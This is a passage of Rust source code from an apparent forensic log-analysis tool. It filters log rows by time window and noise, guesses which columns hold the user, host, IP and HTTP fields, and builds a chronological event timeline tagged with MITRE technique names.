                     ORDER BY epoch_ms ASC, row_num ASC"
                        .to_string()
                };
                let mut stmt = conn.prepare(&sql)?;
                let res = stmt
                    .query_map(rusqlite::params![from_epoch_ms, to_epoch_ms], |r| r.get(0))?
                    .collect::<rusqlite::Result<Vec<_>>>()?;
                res
            };
            return Ok((rows, Some(total.max(0) as usize)));
        }

        // Multi-timestamp path (e.g., MFT MACB / FileSystemEnumeration) or unnormalized tables.
        // For FSE tables, default (`include_access_time = false`) checks ONLY Modification/Change/Created
        // columns and ignores AccessTime-only hits.
        if has_window && !multi_ts_cols.is_empty() {
            let mut select_sql = String::new();
            for c in &multi_ts_cols {
                select_sql.push_str(&format!(", r.{}", db::quote_ident(c)));
            }
            for pc in &path_cols {
                if !multi_ts_cols.contains(pc) {
                    select_sql.push_str(&format!(", r.{}", db::quote_ident(pc)));
                }
            }
            let noise_where = if exclude_noise {
                " WHERE COALESCE(r.norm_noise, '') = ''"
            } else {
                ""
            };
            let check_rt_directly = has_time && !(is_fse && !opts.include_access_time);
            let sql = if check_rt_directly {
                format!(
                    "SELECT r.row_num, rt.epoch_ms {select_sql}
                     FROM rows r
                     LEFT JOIN _row_time rt ON rt.row_num = r.row_num
                     {noise_where}
                     ORDER BY r.row_num ASC"
                )
            } else {
                format!(
                    "SELECT r.row_num, NULL {select_sql}
                     FROM rows r
                     {noise_where}
                     ORDER BY r.row_num ASC"
                )
            };

            let mut path_col_indices: Vec<usize> = Vec::new();
            let mut extra_cols: Vec<String> = Vec::new();
            for pc in &path_cols {
                if let Some(pos) = multi_ts_cols.iter().position(|c| c == pc) {
                    path_col_indices.push(2 + pos);
                } else {
                    let pos = multi_ts_cols.len() + extra_cols.len();
                    extra_cols.push(pc.clone());
                    path_col_indices.push(2 + pos);
                }
            }

            let mut matched_rows: Vec<(i64, i64)> = Vec::new();
            let mut stmt = conn.prepare(&sql)?;
            let mut rows_iter = stmt.query([])?;
            while let Some(r) = rows_iter.next()? {
                if filter_high_risk && !path_col_indices.is_empty() {
                    let mut hr_match = false;
                    for &p_idx in &path_col_indices {
                        if let Ok(Some(val)) = r.get::<_, Option<String>>(p_idx) {
                            if is_high_risk_fse_path(&val) {
                                hr_match = true;
                                break;
                            }
                        }
                    }
                    if !hr_match {
                        continue;
                    }
                }
                let row_num: i64 = r.get(0)?;
                let rt_epoch: Option<i64> = r.get(1).ok().flatten();
                let mut matched_epoch: Option<i64> = if check_rt_directly
                    && epoch_matches_window(rt_epoch, from_epoch_ms, to_epoch_ms)
                {
                    rt_epoch
                } else {
                    None
                };

                if matched_epoch.is_none() {
                    for idx in 0..multi_ts_cols.len() {
                        if let Ok(Some(raw_val)) = r.get::<_, Option<String>>(2 + idx) {
                            let trimmed = raw_val.trim();
                            if trimmed.is_empty() {
                                continue;
                            }
                            let (ep, _) = time::parse_flexible_timestamp(trimmed, true);
                            if epoch_matches_window(ep, from_epoch_ms, to_epoch_ms) {
                                matched_epoch = ep;
                                break;
                            }
                        }
                    }
                }

                if let Some(ep) = matched_epoch {
                    matched_rows.push((ep, row_num));
                }
            }

            matched_rows.sort_by(|a, b| a.0.cmp(&b.0).then_with(|| a.1.cmp(&b.1)));
            let total = matched_rows.len();
            let row_ids: Vec<i64> = match max_events {
                Some(cap) => matched_rows.into_iter().take(cap).map(|(_, rn)| rn).collect(),
                None => matched_rows.into_iter().map(|(_, rn)| rn).collect(),
            };
            return Ok((row_ids, Some(total)));
        }

        if !has_window && !filter_high_risk && !exclude_noise {
            if let Some(cap) = max_events {
                let total: i64 = conn.query_row("SELECT COUNT(*) FROM rows", [], |r| r.get(0))?;
                let rows: Vec<i64> = if has_time {
                    let mut stmt = conn.prepare(
                        "SELECT r.row_num
                         FROM rows r
                         LEFT JOIN _row_time rt ON rt.row_num = r.row_num
                         ORDER BY COALESCE(rt.epoch_ms, 9223372036854775807) ASC, r.row_num ASC
                         LIMIT ?1",
                    )?;
                    let res = stmt
                        .query_map([cap as i64], |r| r.get(0))?
                        .collect::<rusqlite::Result<Vec<_>>>()?;
                    res
                } else {
                    let mut stmt = conn.prepare("SELECT row_num FROM rows ORDER BY row_num ASC LIMIT ?1")?;
                    let res = stmt
                        .query_map([cap as i64], |r| r.get(0))?
                        .collect::<rusqlite::Result<Vec<_>>>()?;
                    res
                };
                return Ok((rows, Some(total.max(0) as usize)));
            }
        }

        // Query rows directly so chronological timeline events are never silently
        // restricted by prior threat scans or persisted _intel_match tables.
        let noise_where = if exclude_noise {
            " WHERE COALESCE(norm_noise, '') = ''"
        } else {
            ""
        };
        let mut stmt = conn.prepare(&format!("SELECT row_num FROM rows{noise_where} ORDER BY row_num ASC"))?;
        let mut rows: Vec<i64> = stmt
            .query_map([], |r| r.get(0))?
            .collect::<rusqlite::Result<Vec<_>>>()?;
        if filter_high_risk {
            rows.retain(|rn| row_matches_fse_high_risk(conn, *rn, &path_cols));
        }
        return Ok((rows, None));
    }

    let clean: Vec<String> = keywords.iter().map(|k| k.trim().to_string()).filter(|k| !k.is_empty()).collect();
    let mut filtered_rows = Vec::new();
    crate::intel::universal_ioc::visit_literal_matches(conn, columns, &clean, |row, _| {
        filtered_rows.push(row);
    })?;
    if exclude_noise {
        filtered_rows.retain(|rn| {
            conn.query_row(
                "SELECT COALESCE(norm_noise, '') = '' FROM rows WHERE row_num = ?1",
                [rn],
                |r| r.get::<_, bool>(0),
            )
            .unwrap_or(true)
        });
    }
    if filter_high_risk {
        filtered_rows.retain(|rn| row_matches_fse_high_risk(conn, *rn, &path_cols));
    }
    Ok((filtered_rows, None))
}

#[derive(Debug, Clone, Default)]
pub struct ResolvedTimelineColumns {
    pub user_col: Option<String>,
    pub host_col: Option<String>,
    pub ip_col: Option<String>,
    pub action_col: Option<String>,
    pub raw_time_col: Option<String>,
    pub method_col: Option<String>,
    pub status_col: Option<String>,
    pub substatus_col: Option<String>,
    pub uri_col: Option<String>,
    pub query_col: Option<String>,
    pub bytes_col: Option<String>,
    pub user_agent_col: Option<String>,
    pub referer_col: Option<String>,
    pub detail_col: Option<String>,
}

pub fn http_status_description(code_str: &str) -> Option<&'static str> {
    match code_str.trim() {
        "200" => Some("200 OK"),
        "201" => Some("201 Created"),
        "202" => Some("202 Accepted"),
        "204" => Some("204 No Content"),
        "301" => Some("301 Moved Permanently"),
        "302" => Some("302 Found"),
        "304" => Some("304 Not Modified"),
        "400" => Some("400 Bad Request"),
        "401" => Some("401 Unauthorized"),
        "403" => Some("403 Forbidden"),
        "404" => Some("404 Not Found"),
        "405" => Some("405 Method Not Allowed"),
        "408" => Some("408 Request Timeout"),
        "429" => Some("429 Too Many Requests"),
        "500" => Some("500 Internal Server Error"),
        "502" => Some("502 Bad Gateway"),
        "503" => Some("503 Service Unavailable"),
        "504" => Some("504 Gateway Timeout"),
        _ => None,
    }
}

pub fn format_json_value(val: &serde_json::Value) -> String {
    match val {
        serde_json::Value::Object(map) => {
            let mut entries: Vec<String> = Vec::new();
            for (k, v) in map {
                match v {
                    serde_json::Value::String(s) => entries.push(format!("{k}={s}")),
                    serde_json::Value::Number(n) => entries.push(format!("{k}={n}")),
                    serde_json::Value::Bool(b) => entries.push(format!("{k}={b}")),
                    serde_json::Value::Null => {},
                    _ => entries.push(format!("{k}={v}")),
                }
            }
            entries.join(", ")
        }
        serde_json::Value::Array(arr) => {
            serde_json::to_string(arr).unwrap_or_default()
        }
        _ => val.to_string(),
    }
}

pub fn synthesize_event_details(
    status: Option<&str>,
    method: Option<&str>,
    uri: Option<&str>,
    query: Option<&str>,
    bytes: Option<&str>,
    user_agent: Option<&str>,
    referer: Option<&str>,
    substatus: Option<&str>,
    detail: Option<&str>,
) -> Option<String> {
    let mut parts: Vec<String> = Vec::new();

    if let Some(s) = status.map(str::trim).filter(|s| !s.is_empty() && *s != "-") {
        let status_desc = if let Some(desc) = http_status_description(s) {
            let reason = desc.strip_prefix(s).map(str::trim).unwrap_or(desc);
            if let Some(sub) = substatus.map(str::trim).filter(|x| !x.is_empty() && *x != "-" && *x != "0") {
                format!("[{s}.{sub} {reason}]")
            } else {
                format!("[{desc}]")
            }
        } else if s.chars().all(|c| c.is_ascii_digit()) {
            if let Some(sub) = substatus.map(str::trim).filter(|x| !x.is_empty() && *x != "-" && *x != "0") {
                format!("[Status {s}.{sub}]")
            } else {
                format!("[Status {s}]")
            }
        } else {
            format!("[{s}]")
        };
        parts.push(status_desc);
    }

    if let Some(m) = method.map(str::trim).filter(|s| !s.is_empty() && *s != "-") {
        parts.push(format!("method={m}"));
    }

    if let Some(u) = uri.map(str::trim).filter(|s| !s.is_empty() && *s != "-") {
        parts.push(format!("path={u}"));
    }

    if let Some(q) = query.map(str::trim).filter(|s| !s.is_empty() && *s != "-") {
        parts.push(format!("query={q}"));
    }

    if let Some(b) = bytes.map(str::trim).filter(|s| !s.is_empty() && *s != "-") {
        if b.chars().all(|c| c.is_ascii_digit()) {
            parts.push(format!("bytes={b}"));
        } else {
            parts.push(format!("size={b}"));
        }
    }

    if let Some(ua) = user_agent.map(str::trim).filter(|s| !s.is_empty() && *s != "-") {
        parts.push(format!("agent={ua}"));
    }

    if let Some(ref_val) = referer.map(str::trim).filter(|s| !s.is_empty() && *s != "-") {
        parts.push(format!("referer={ref_val}"));
    }

    if let Some(d) = detail.map(str::trim).filter(|s| !s.is_empty() && *s != "-") {
        if (d.starts_with('{') && d.ends_with('}')) || (d.starts_with('[') && d.ends_with(']')) {
            if let Ok(val) = serde_json::from_str::<serde_json::Value>(d) {
                let formatted = format_json_value(&val);
                if !formatted.is_empty() {
                    parts.push(formatted);
                }
            } else {
                parts.push(d.to_string());
            }
        } else if Some(d) != uri && Some(d) != method && Some(d) != query {
            parts.push(d.to_string());
        }
    }

    if parts.is_empty() {
        None
    } else {
        Some(parts.join(" | "))
    }
}

pub fn is_device_category_or_type_col(name: &str) -> bool {
    let l = name.to_ascii_lowercase().replace(['_', '-', ' '], "");
    l.contains("devicetype")
        || l.contains("devicemodel")
        || l.contains("devicecategory")
        || l.contains("deviceos")
        || l.contains("devicevendor")
        || l.contains("devicestatus")
        || l.contains("deviceaction")
        || l.contains("platform")
        || l.contains("hosted")
        || l.contains("ghost")
        || l.contains("browser")
        || l.contains("useragent")
}

pub fn format_combined_host_ip(host_val: Option<&str>, ip_val: Option<&str>) -> Option<String> {
    let is_generic_device = |v: &str| {
        let l = v.trim().to_ascii_lowercase();
        matches!(
            l.as_str(),
            "" | "pc" | "mac" | "other" | "unknown" | "none" | "null" | "n/a" | "na" | "true" | "false" | "windows" | "linux" | "ios" | "android"
        )
    };
    let h = host_val.map(str::trim).filter(|s| !is_generic_device(s));
    let ip = ip_val.map(str::trim).filter(|s| !s.is_empty() && !is_generic_device(s));

    match (h, ip) {
        (Some(host), Some(ip_addr)) if host.eq_ignore_ascii_case(ip_addr) => Some(ip_addr.to_string()),
        (Some(host), Some(ip_addr)) => {
            if (host.len() == 36 || host.len() == 32) && host.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                Some(format!("{ip_addr} [{host}]"))
            } else {
                Some(format!("{host} ({ip_addr})"))
            }
        }
        (None, Some(ip_addr)) => Some(ip_addr.to_string()),
        (Some(host), None) => Some(host.to_string()),
        (None, None) => None,
    }
}

pub fn resolve_timeline_columns(
    columns: &[db::ColumnMeta],
    role_map: &HashMap<String, String>,
) -> ResolvedTimelineColumns {
    let user_col = role_map.get("user").cloned().or_else(|| {
        columns
            .iter()
            .find(|c| {
                let l = c.original_name.to_lowercase();
                (l.contains("user") || l.contains("account") || l.contains("username") || l.contains("upn") || l.contains("actor"))
                    && !l.contains("hosted")
                    && !l.contains("useragent")
                    && !l.contains("user_agent")
            })
            .map(|c| c.sql_name.clone())
    });

    let ip_col = role_map.get("ip").cloned().or_else(|| {
        columns
            .iter()
            .find(|c| {
                if c.inferred_type == "ip" {
                    return true;
                }
                let l = c.original_name.to_lowercase().replace(['_', '-', ' '], "");
                l.contains("clientip")
                    || l.contains("sourceip")
                    || l.contains("ipaddress")
                    || l.contains("remoteip")
                    || l.contains("actorip")
                    || l.contains("srcip")
                    || l.contains("dstip")
                    || l == "ip"
            })
            .map(|c| c.sql_name.clone())
    });

    let host_col = role_map
        .get("host")
        .cloned()
        .filter(|c| !is_device_category_or_type_col(c))
        .or_else(|| {
            columns
                .iter()
                .find(|c| {
                    let l = c.original_name.to_lowercase();
                    if is_device_category_or_type_col(&l) {
                        return false;
                    }
                    (l.contains("computername")
                        || l.contains("workstation")
                        || l.contains("machinename")
                        || l.contains("hostname")
                        || l.contains("deviceid")
                        || l.contains("device_id")
                        || l.contains("devicename")
                        || l.contains("computer")
                        || l.contains("machine")
                        || l.contains("host")
                        || l.contains("dvc"))
                        && Some(&c.sql_name) != ip_col.as_ref()
                        && Some(&c.sql_name) != user_col.as_ref()
                })
                .map(|c| c.sql_name.clone())
        });

    let action_col = role_map
        .get("commandline")
        .cloned()
        .or_else(|| role_map.get("process_name").cloned())
        .or_else(|| role_map.get("operation").cloned())
        .or_else(|| {
            columns
                .iter()
                .find(|c| {
                    let l = c.original_name.to_lowercase();
                    (l.contains("operation")
                        || l.contains("activity")
                        || l.contains("command")
                        || l.contains("process")
                        || l.contains("action")
                        || l.contains("event_name")
                        || l.contains("eventname")
                        || l.contains("workload")
                        || l.contains("event")
                        || (l.contains("request") && !l.contains("request_id") && !l.contains("requestid"))
                        || l.contains("message")
                        || l.contains("detail"))
                        && Some(&c.sql_name) != user_col.as_ref()
                        && Some(&c.sql_name) != host_col.as_ref()
                        && Some(&c.sql_name) != ip_col.as_ref()
                        && !l.contains("hosted")
                })
                .map(|c| c.sql_name.clone())
        })
        .or_else(|| {
            columns
                .iter()
                .find(|c| {
                    c.inferred_type == "text"
                        && Some(&c.sql_name) != user_col.as_ref()
                        && Some(&c.sql_name) != host_col.as_ref()
                        && Some(&c.sql_name) != ip_col.as_ref()
                        && !c.original_name.to_lowercase().contains("hosted")
                })
                .map(|c| c.sql_name.clone())
        });

    let raw_time_col = role_map.get("timestamp").cloned().or_else(|| {
        const CANONICAL_TIMESTAMPS: &[&str] = &[
            "timegenerated",
            "timestamp",
            "date_time_utc_24hr",
            "createddatetime",
            "creationdate",
            "creationtime",
            "eventtime",
            "activitydatetime",
            "datetime",
            "date_time",
            "event_timestamp",
            "time",
            "date",
        ];
        for canonical in CANONICAL_TIMESTAMPS {
            if let Some(col) = columns.iter().find(|c| {
                let l = c.sql_name.to_lowercase();
                let orig = c.original_name.to_lowercase().replace([' ', '/', '(', ')', '_', '-'], "");
                l == *canonical || orig == canonical.replace('_', "")
            }) {
                return Some(col.sql_name.clone());
            }
        }
        columns
            .iter()
            .find(|c| c.inferred_type == "timestamp" || c.original_name.to_lowercase().contains("time") || c.original_name.to_lowercase().contains("date"))
            .map(|c| c.sql_name.clone())
    });

    let method_col = role_map.get("method").cloned().or_else(|| {
        columns.iter().find(|c| {
            let l = c.original_name.to_lowercase().replace(['_', '-', ' '], "");
            l == "method" || l == "csmethod" || l == "httpmethod" || l == "verb" || l == "requestmethod"
        }).map(|c| c.sql_name.clone())
    });

    let status_col = role_map.get("status").cloned().or_else(|| {
        columns.iter().find(|c| {
            let l = c.original_name.to_lowercase().replace(['_', '-', ' '], "");
            l == "status" || l == "scstatus" || l == "statuscode" || l == "httpstatus" 
                || l == "responsestatus" || l == "responsecode" || l == "resultcode"
        }).map(|c| c.sql_name.clone())
    });

    let substatus_col = role_map.get("substatus").cloned().or_else(|| {
        columns.iter().find(|c| {
            let l = c.original_name.to_lowercase().replace(['_', '-', ' '], "");
            l == "scsubstatus" || l == "substatus" || l == "scwin32status" || l == "win32status"
        }).map(|c| c.sql_name.clone())
    });

    let uri_col = role_map.get("uri").cloned().or_else(|| {
        columns.iter().find(|c| {
            let l = c.original_name.to_lowercase().replace(['_', '-', ' '], "");
            l == "csuristem" || l == "uristem" || l == "requesturi" || l == "uri" || l == "url"
                || l == "path" || l == "csuri" || l == "stem" || l == "targetpath"
        }).map(|c| c.sql_name.clone())
    });

    let query_col = role_map.get("query").cloned().or_else(|| {
        columns.iter().find(|c| {
            let l = c.original_name.to_lowercase().replace(['_', '-', ' '], "");
            l == "csuriquery" || l == "uriquery" || l == "query" || l == "querystring"
                || l == "params" || l == "parameters" || l == "args" || l == "arguments"
        }).map(|c| c.sql_name.clone())
    });

    let bytes_col = role_map.get("bytes").cloned().or_else(|| {
        columns.iter().find(|c| {
            let l = c.original_name.to_lowercase().replace(['_', '-', ' '], "");
            l == "scbytes" || l == "bytessent" || l == "bodybytessent" || l == "bytes"
                || l == "contentlength" || l == "csbytes" || l == "size"
        }).map(|c| c.sql_name.clone())
    });

    let user_agent_col = role_map.get("useragent").cloned().or_else(|| {
        columns.iter().find(|c| {
            let l = c.original_name.to_lowercase().replace(['_', '-', ' ', '(', ')'], "");
            l == "useragent" || l == "csuseragent" || l == "agent"
        }).map(|c| c.sql_name.clone())
    });

    let referer_col = role_map.get("referer").cloned().or_else(|| {
        columns.iter().find(|c| {
            let l = c.original_name.to_lowercase().replace(['_', '-', ' ', '(', ')'], "");
            l == "referer" || l == "csreferer" || l == "referrer"
        }).map(|c| c.sql_name.clone())
    });

    let detail_col = role_map.get("details").cloned().or_else(|| {
        columns.iter().find(|c| {
            let l = c.original_name.to_lowercase().replace(['_', '-', ' '], "");
            (l == "detail" || l == "details" || l == "message" || l == "msg"
                || l == "rawrecord" || l == "rawlog" || l == "logline" || l == "payload"
                || l == "json" || l == "properties" || l == "eventdata" || l == "extra" || l == "data"
                || l == "commandline" || l == "scriptblocktext" || l == "targetfilename" || l == "filepath")
                && Some(&c.sql_name) != user_col.as_ref()
                && Some(&c.sql_name) != host_col.as_ref()
                && Some(&c.sql_name) != ip_col.as_ref()
                && Some(&c.sql_name) != action_col.as_ref()
                && Some(&c.sql_name) != uri_col.as_ref()
        }).map(|c| c.sql_name.clone())
    });

    ResolvedTimelineColumns {
        user_col,
        host_col,
        ip_col,
        action_col,
        raw_time_col,
        method_col,
        status_col,
        substatus_col,
        uri_col,
        query_col,
        bytes_col,
        user_agent_col,
        referer_col,
        detail_col,
    }
}

fn timeline_section(
    conn: &Connection,
    columns: &[ColumnMeta],
    keywords: &[String],
    row_ids: &[i64],
) -> Result<(AnalystSection, Option<(usize, String, String)>)> {
    let kw_desc = if keywords.is_empty() {
        "all notable events".to_string()
    } else {
        format!("'{}'", keywords.join("', '"))
    };

    if row_ids.is_empty() {
        return Ok((
            AnalystSection {
                heading: "Keyword Timeline".to_string(),
                lines: vec![AnalystLine {
                    text: format!("No events found matching {kw_desc}."),
                    rows: Vec::new(),
                }],
            },
            Some((0, kw_desc, String::new())),
        ));
    }

    let has_time = row_time_available(conn)?;
    let roles = load_active_roles(conn)?;
    let role_map: HashMap<String, String> = roles.into_iter().collect();
    let resolved = resolve_timeline_columns(columns, &role_map);

    conn.execute(
        "CREATE TEMP TABLE IF NOT EXISTS _timeline_temp (row_num INTEGER PRIMARY KEY)",
        [],
    )?;
    conn.execute("DELETE FROM _timeline_temp", [])?;
    {
        let mut insert_stmt =
            conn.prepare("INSERT OR IGNORE INTO _timeline_temp (row_num) VALUES (?1)")?;
        for r in row_ids {
            insert_stmt.execute([r])?;
        }
    }

    let raw_time_sql = resolved
        .raw_time_col
        .as_ref()
        .map(|c| format!(", r.{}", db::quote_ident(c)))
        .unwrap_or_default();
    let user_sql = resolved
        .user_col
        .as_ref()
        .map(|c| format!(", r.{}", db::quote_ident(c)))
        .unwrap_or_default();
    let host_sql = resolved
        .host_col
        .as_ref()
        .map(|c| format!(", r.{}", db::quote_ident(c)))
        .unwrap_or_default();
    let ip_sql = resolved
        .ip_col
        .as_ref()
        .map(|c| format!(", r.{}", db::quote_ident(c)))
        .unwrap_or_default();
    let action_sql = resolved
        .action_col
        .as_ref()
        .map(|c| format!(", r.{}", db::quote_ident(c)))
        .unwrap_or_default();

    let query = if has_time {
        format!(
            "SELECT r.row_num, rt.epoch_ms, rt.utc_text {raw_time_sql} {user_sql} {host_sql} {ip_sql} {action_sql}
             FROM _timeline_temp t
             JOIN rows r ON r.row_num = t.row_num
             LEFT JOIN _row_time rt ON rt.row_num = r.row_num
             ORDER BY COALESCE(rt.epoch_ms, 9223372036854775807) ASC, r.row_num ASC"
        )
    } else {
        format!(
            "SELECT r.row_num, NULL, NULL {raw_time_sql} {user_sql} {host_sql} {ip_sql} {action_sql}
             FROM _timeline_temp t
             JOIN rows r ON r.row_num = t.row_num
             ORDER BY r.row_num ASC"
        )
    };

    let mut intel_map: HashMap<i64, Vec<String>> = HashMap::new();
    if table_exists(conn, "_intel_match")? {
        let intel_query = "SELECT m.row_num, m.technique_id, m.technique_name
             FROM _intel_match m
             JOIN _timeline_temp t ON t.row_num = m.row_num
             ORDER BY m.score DESC";
        if let Ok(mut stmt) = conn.prepare(intel_query) {
            if let Ok(rows) = stmt.query_map([], |r| {
                Ok((
                    r.get::<_, i64>(0)?,
                    r.get::<_, String>(1)?,
                    r.get::<_, String>(2)?,
                ))
            }) {
                for item in rows.flatten() {
                    let entry = intel_map.entry(item.0).or_default();
                    if entry.len() < 2 {
                        entry.push(format!("{} {}", item.1, item.2));
                    }
                }
            }
        }
    }

    struct TimelineRowData {
        row_num: i64,
        epoch_ms: Option<i64>,
        utc_text: Option<String>,
        user: Option<String>,
        host: Option<String>,
        action: Option<String>,
    }

    let mut stmt = conn.prepare(&query)?;
    let mut col_offset = 3;
    let raw_time_idx = if resolved.raw_time_col.is_some() {
        let idx = col_offset;
        col_offset += 1;
        Some(idx)
    } else {
        None
    };
    let user_idx = if resolved.user_col.is_some() {
        let idx = col_offset;
        col_offset += 1;
        Some(idx)
    } else {
        None
    };
    let host_idx = if resolved.host_col.is_some() {
        let idx = col_offset;
        col_offset += 1;
        Some(idx)
    } else {
        None
    };
    let ip_idx = if resolved.ip_col.is_some() {
        let idx = col_offset;
        col_offset += 1;
        Some(idx)
    } else {
        None
    };
    let action_idx = if resolved.action_col.is_some() {
        let idx = col_offset;
        Some(idx)
    } else {
        None
    };

    let mut timeline_rows: Vec<TimelineRowData> = stmt
        .query_map([], |r| {
            let epoch_ms: Option<i64> = r.get(1)?;
            let utc_text: Option<String> = r.get(2)?;
            let raw_time = raw_time_idx.and_then(|idx| r.get::<_, Option<String>>(idx).ok().flatten());
            let user = user_idx.and_then(|idx| r.get::<_, Option<String>>(idx).ok().flatten());
            let host_raw = host_idx.and_then(|idx| r.get::<_, Option<String>>(idx).ok().flatten());
            let ip_raw = ip_idx.and_then(|idx| r.get::<_, Option<String>>(idx).ok().flatten());
            let action =
                action_idx.and_then(|idx| r.get::<_, Option<String>>(idx).ok().flatten());

            let mut final_epoch = epoch_ms;
            let mut final_utc = utc_text;
            if final_epoch.is_none() && raw_time.is_some() {
                let (fe, fu) = time::parse_flexible_timestamp(raw_time.as_ref().unwrap(), true);
                if fe.is_some() {
                    final_epoch = fe;
                }
                if fu.is_some() {
                    final_utc = fu;
                }
            }
            let host = format_combined_host_ip(host_raw.as_deref(), ip_raw.as_deref());

            Ok(TimelineRowData {
                row_num: r.get(0)?,
                epoch_ms: final_epoch,
                utc_text: final_utc,
                user,
                host,
                action,
            })
        })?
        .collect::<rusqlite::Result<Vec<_>>>()?;

    timeline_rows.sort_by(|a, b| {
        match (a.epoch_ms, b.epoch_ms) {
            (Some(ea), Some(eb)) => ea.cmp(&eb).then_with(|| a.row_num.cmp(&b.row_num)),
            (Some(_), None) => std::cmp::Ordering::Less,
            (None, Some(_)) => std::cmp::Ordering::Greater,
            (None, None) => a.row_num.cmp(&b.row_num),
        }
    });

    let mut first_epoch: Option<i64> = None;
    let mut last_epoch: Option<i64> = None;
    let mut prev_epoch: Option<i64> = None;

    for row in &timeline_rows {
        if let Some(ep) = row.epoch_ms {
            if first_epoch.is_none() {
                first_epoch = Some(ep);
            }
            last_epoch = Some(ep);
        }
    }

    let duration_str = match (first_epoch, last_epoch) {
        (Some(start), Some(end)) if end >= start => format_duration_ms(end - start),
        _ => String::new(),
    };

    let span_summary = if !duration_str.is_empty() {
        format!(" (spanning {duration_str})")
    } else {
        String::new()
    };

    let all_matching_ids: Vec<i64> = timeline_rows.iter().map(|r| r.row_num).collect();
    let total_count = all_matching_ids.len();

    let mut lines = Vec::new();
    lines.push(AnalystLine {
        text: format!(
            "Chronological sequence: {total_count} matching events identified for {kw_desc}{span_summary}."
        ),
        rows: all_matching_ids,
    });

    for row in timeline_rows.iter().take(MAX_NARRATED_TIMELINE_EVENTS) {
        let delta_str = match (row.epoch_ms, prev_epoch) {
            (Some(curr), Some(prev)) if curr >= prev => {
                format!("+{}", format_duration_ms(curr - prev))
            }
            (Some(_), None) => "+0s".to_string(),
            _ => String::new(),
        };
        if let Some(ep) = row.epoch_ms {
            prev_epoch = Some(ep);
        }

        let time_part = if let Some(ref utc) = row.utc_text {
            let d_tag = if !delta_str.is_empty() {
                format!(" ({delta_str})")
            } else {
                String::new()
            };
            format!("{utc}{d_tag}")
        } else {
            format!("Row #{}", row.row_num)
        };

        let mut details = Vec::new();
        if let Some(ref u) = row.user {
            if !u.trim().is_empty() {
                details.push(format!("user {u}"));
            }
        }
        if let Some(ref h) = row.host {
            if !h.trim().is_empty() {
                details.push(format!("on host {h}"));
            }
        }
        let actor_host_str = if details.is_empty() {
            String::new()
        } else {
            format!("{}: ", details.join(" "))
        };

        let action_str = row.action.as_deref().unwrap_or("").trim();
        let action_display = if action_str.len() > 120 {
            format!("{}...", safe_truncate_str(action_str, 117))
        } else if !action_str.is_empty() {
            action_str.to_string()
        } else {
            "event recorded".to_string()
        };

        let mitre_tags = if let Some(tags) = intel_map.get(&row.row_num) {
            format!(" [{}]", tags.join(" | "))
        } else {
            String::new()
        };

        lines.push(AnalystLine {
            text: format!("{time_part} — {actor_host_str}{action_display}{mitre_tags}"),
            rows: vec![row.row_num],
        });
    }

    if total_count > MAX_NARRATED_TIMELINE_EVENTS {
        lines.push(AnalystLine {
            text: format!(
                "… and {} more events in sequence. Use 'View in Table' above to browse all {total_count} events in chronological order.",
                total_count - MAX_NARRATED_TIMELINE_EVENTS
            ),
            rows: Vec::new(),
        });
    }

    Ok((
        AnalystSection {
            heading: "Keyword Timeline".to_string(),
            lines,
        },
        Some((total_count, kw_desc, duration_str)),
    ))
}

pub fn extract_correlated_events_for_rows(
    conn: &rusqlite::Connection,
    columns: &[db::ColumnMeta],
    row_ids: &[i64],
    file_name: &str,
    file_path: &str,
) -> Vec<CorrelatedTimelineEvent> {
    let (events, _) = extract_correlated_events_for_rows_windowed(
        conn, columns, row_ids, file_name, file_path, None, None, None,
    );
    events
}

pub fn extract_correlated_events_for_rows_windowed(
    conn: &rusqlite::Connection,
    columns: &[db::ColumnMeta],
    row_ids: &[i64],
    file_name: &str,
    file_path: &str,
    from_epoch_ms: Option<i64>,
    to_epoch_ms: Option<i64>,
    max_events: Option<usize>,
) -> (Vec<CorrelatedTimelineEvent>, usize) {
    extract_correlated_events_for_rows_windowed_with_options(
        conn,
        columns,
        row_ids,
        file_name,
        file_path,
        from_epoch_ms,
        to_epoch_ms,
        max_events,
        &TimelineFilterOptions::default(),
    )
}

pub fn extract_correlated_events_for_rows_windowed_with_options(
    conn: &rusqlite::Connection,
    columns: &[db::ColumnMeta],
    row_ids: &[i64],
    file_name: &str,
    file_path: &str,
    from_epoch_ms: Option<i64>,
    to_epoch_ms: Option<i64>,
    max_events: Option<usize>,
    opts: &TimelineFilterOptions,
) -> (Vec<CorrelatedTimelineEvent>, usize) {
    if row_ids.is_empty() {
        return (Vec::new(), 0);
    }

    let has_time = row_time_available(conn).unwrap_or(false);
    let has_window = from_epoch_ms.is_some() || to_epoch_ms.is_some();
    let is_fse = is_fse_table(columns);
    let multi_ts_cols = if has_window {
        candidate_timestamp_columns_with_options(conn, columns, opts.include_access_time)
    } else {
        Vec::new()
    };
    let use_single_row_time_sql = has_time && multi_ts_cols.len() <= 1 && !(is_fse && !opts.include_access_time);
    let roles = load_active_roles(conn).unwrap_or_default();
    let role_map: HashMap<String, String> = roles.into_iter().collect();
    let resolved = resolve_timeline_columns(columns, &role_map);

    let _ = conn.execute(
        "CREATE TEMP TABLE IF NOT EXISTS _timeline_temp (row_num INTEGER PRIMARY KEY)",
        [],
    );
    // Batch temp inserts inside a SAVEPOINT so large hunts do not trigger one fsync per row.
    let _ = conn.execute_batch("SAVEPOINT _lp_timeline_tmp; DELETE FROM _timeline_temp;");
    if let Ok(mut insert_stmt) =
        conn.prepare("INSERT OR IGNORE INTO _timeline_temp (row_num) VALUES (?1)")
    {
        for r in row_ids {
            let _ = insert_stmt.execute([r]);
        }
    }
    let _ = conn.execute_batch("RELEASE SAVEPOINT _lp_timeline_tmp;");

    // Compute exact file-level matched count up front when single-column _row_time is used.
    let mut sql_total_matched: Option<usize> = None;
    if use_single_row_time_sql {
        if has_window {
            if let Ok(cnt) = conn.query_row(
                "SELECT COUNT(*)
                 FROM _timeline_temp t
                 JOIN _row_time rt ON rt.row_num = t.row_num
                 WHERE (?1 IS NULL OR rt.epoch_ms >= ?1)
                   AND (?2 IS NULL OR rt.epoch_ms <= ?2)",
                rusqlite::params![from_epoch_ms, to_epoch_ms],
                |r| r.get::<_, i64>(0),
            ) {
                let c = cnt.max(0) as usize;
                sql_total_matched = Some(c);
                if c == 0 {
                    return (Vec::new(), 0);
                }
            }
        } else {
            sql_total_matched = Some(row_ids.len());
        }
    } else if !has_window {
        sql_total_matched = Some(row_ids.len());
    }

    // Build ordered list of unique columns to query
    let mut selected_cols: Vec<String> = Vec::new();
    let mut add_col = |col_opt: &Option<String>| {
        if let Some(ref c) = col_opt {
            if !selected_cols.contains(c) {
                selected_cols.push(c.clone());
            }
        }
    };
    add_col(&resolved.raw_time_col);
